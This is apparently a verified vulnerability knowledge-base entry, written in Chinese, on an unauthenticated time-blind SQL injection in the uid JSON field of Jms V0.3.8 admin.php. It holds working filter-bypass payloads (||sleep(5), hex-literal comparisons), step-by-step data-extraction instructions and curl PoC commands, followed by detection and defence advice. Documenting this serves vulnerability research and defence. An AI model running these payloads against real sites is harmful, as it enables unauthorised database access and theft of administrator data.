---
id: web-generic-sqli-jms-admin-json-uid-rpl-filter-time-blind
title: 金微手机商城 Jms V0.3.8 admin.php：JSON 请求体 act/uid 直拼 ID 查询，Rpl 过滤空格与引号后用 || 与十六进制做时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: json-body-sql-injection-time-blind-hex-literal-floor-filter-bypass
tags:
- jms
- php
- sqli
- time-blind
- json-body
- filter-bypass
- mysql
- hex-literal
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: V0.3.8（原文审计版本；未给出修复版本/完整区间）
verification:
  verified_by: verifier-V927
  verified_at: '2026-11-17T21:16:40+08:00'
  notes: 已对照原文与图01-10核对：图02 admin.php 源码 $m=file_get_contents('php://input') → Dec($m,true)，act!=idx&&act!=lgn 时 Qra(Qry('Select Nr,Ns From '.$pre.'admin Where Nh=0 And ID='.$m['uid']))，查询在 sid 校验前，未认证；图03 Dec=json_decode+json_last_error+Rpl；图04 Rpl 删 chr(0)-chr(32) 并替换全角字节序列（引号/反斜杠等黑名单为原文作者描述，截图未完整展示）；图05/06 SQL 与 Qry(mysqli_query) 无过滤；图08-10 演示站 ||sleep(5) 成倍延时、0x6a 延时/0x6b 无延时与原文一致，|| 作逻辑或前提已注明。affected_versions 按原文'该版本为金微手机商城 V0.3.8版本'标记为原文审计版本。dedup 复核：top 候选 ZTJmessage/SeaCMS/FilePress 为其他产品不同 sink，非同链。未验证点：Rpl 对引号/反斜杠的具体过滤实现截图未完整显示，payload 本身无引号故不受影响。
url: /docs/web/generic/sqli/web-generic-sqli-jms-admin-json-uid-rpl-filter-time-blind/
draft: false
kb_aliases:
- 金微手机商城 SQL 注入
- Jms admin.php 注入
- uid 参数时间盲注
- '|| sleep 无空格盲注'
- Rpl 过滤绕过 SQL 注入
---

# 一句话结论

金微手机商城（Jms）V0.3.8 的 `/admin.php` 在未登录状态下从 `php://input` 读取 JSON 请求体，`Dec()`（json_decode + Rpl 过滤）处理后未对 `uid` 做数值校验，直接拼接进 `Select Nr,Ns From <prefix>admin Where Nh=0 And ID=<uid>`；虽然 Rpl 会删除空字符/控制字符/空格并对引号等字符做黑名单过滤，仍可用 MySQL 逻辑或 `||` 加 `0x` 十六进制字面量构造无空格、无引号的时间盲注，`213123213121||sleep(5)` 即可在官方演示站观察到成倍延时。

# 原理

- **入口与数据流**：`admin.php` 执行 `$m = file_get_contents("php://input")`，随后 `$m = Dec($m, true)`。`Dec($s, $c=false)` 先 `json_decode($s, true)`，失败则 `die('{"msg":"Request JSON Parse Error."}')`，成功时因 `$c=true` 返回 `Rpl($s)`。`Rpl()` 递归遍历数组，对字符串逐个删除 `chr(0)` 到 `chr(32)`（即全部控制字符与空格），并对若干全角/特殊字节序列做替换；作者说明其过滤目标是不可显示字符、空格以及 `\ * ' " %` 等。
- **注入点**：当 `$m["act"] != "idx"` 且 `$m["act"] != "lgn"` 时进入查询分支：`$r = Qra(Qry("Select Nr,Ns From " . $pre . "admin Where Nh=0 And ID=" . $m["uid"]))`。`Qry()` 仅做 `mysqli_query($conn, $s)`，无额外转义，`uid` 可控制整段 SQL 尾部。由于查询在登录/会话校验之前执行，该注入是未认证的。
- **为什么过滤后仍可注入**：过滤只是删除黑名单字符，并没有改变“参数拼进 SQL”这一结构。空格被删后，MySQL 允许在 `||`、括号、逗号、关键字与括号之间不加空白：`213123213121||sleep(5)`、`if(substr((select(group_concat(table_name))from(information_schema.tables)where(table_schema)=database()),1,1)=0x6a,sleep(5),1)` 均可直接执行。单引号被过滤时，MySQL 的十六进制字面量 `0x6a` 等价于字符串 `'j'`，且不含引号，可继续做字符比较。
- **时间 oracle**：`||` 在 MySQL 中即逻辑 OR，`sleep(5)` 返回 0 前会休眠 5 秒，因此 `数值||sleep(5)` 恒触发延时；`if(条件,sleep(5),1)` 则按条件真假决定是否延时。由于查询会扫描 `admin` 表的多行，OR 条件在每行上各求值一次，演示站 `sleep(5)` 实测总延时约 10 秒（两行），这一“延时成倍”也是该用法的可观察特征。语句执行失败或未满足会返回 `{"msg":"连接超时，请重新登录！"}`，与延时形成差异。

# 触发条件

- 目标为金微手机商城 Jms V0.3.8，`/admin.php` 可达，后端 MySQL/MariaDB（`||` 默认为逻辑 OR，`sql_mode` 未启用 `PIPES_AS_CONCAT`）。
- 可直接 POST 原始 JSON 请求体；`Content-Type` 不影响，源码读取的是 `php://input` 原始 body。
- `act` 取任意非 `idx`/`lgn` 值即可进入注入分支，无需登录。

# 利用步骤

1. 基线请求：`POST /jms/admin.php`，body 为 `{"act":"f1hgb","uid":"213123213121||sleep(5)"}`，观察响应时间；演示站约 10 秒（多行各执行一次 sleep）。
2. 猜解表名首字符：`{"act":"f1hgb","uid":"213123213121||(if(substr((select(group_concat(table_name))from(information_schema.tables)where(table_schema)=database()),1,1)=0x6a,sleep(5),1))"}`。`0x6a` 即 `j`，首字符为 j 时延时；换成 `0x6b`（k）则无延时。
3. 移动 `substr` 的起始位、替换查询表达式，按同样方式逐字符取库名、表名、列名与管理员数据；所有字符串比较用十六进制字面量，避免引号被过滤。

# PoC

```bash
# 时间盲注基线（响应时间显著变长即注入成立）
curl -s -o /dev/null -w '%{time_total}\n' -X POST 'http://target/jms/admin.php' \
  --data-binary '{"act":"f1hgb","uid":"213123213121||sleep(5)"}'

# 条件延时：数据库表名首字符是否为 j
curl -s -o /dev/null -w '%{time_total}\n' -X POST 'http://target/jms/admin.php' \
  --data-binary '{"act":"f1hgb","uid":"213123213121||(if(substr((select(group_concat(table_name))from(information_schema.tables)where(table_schema)=database()),1,1)=0x6a,sleep(5),1))"}'
```

# 变体与关联

- `||` 作为逻辑或仅在 MySQL/MariaDB（未开启 `PIPES_AS_CONCAT`）成立；若后端为 MSSQL/Oracle，`||` 语义不同，需要改为 `AND`/`OR` 或布尔盲注。
- 同类过滤还可配合注释 `/**/`、换行、括号替代空格；十六进制字面量是引号被过滤时的通用替代。
- 关联通用原语：JSON 请求体 `json_decode` 后直接拼 SQL、应用层黑名单字符过滤（删字符而非参数化）导致的注入。

# 检测与防御

- **检测**：审计 `/admin.php` 等入口中 `php://input` + `json_decode` 后直接拼接 SQL 的代码；流量侧关注 JSON body 中出现 `||`、`sleep(`、`if(substr(`、`information_schema`、长串 `0x` 十六进制字面量，以及响应时长的成倍异常。
- **防御**：`uid` 等标识参数强制 `intval()`/参数化查询（PDO prepared statement）；`act` 使用白名单分发；不要依赖 `Rpl` 这类删除黑名单字符的过滤，它无法阻止结构化注入，应改为绑定参数并对输出类型做严格校验。
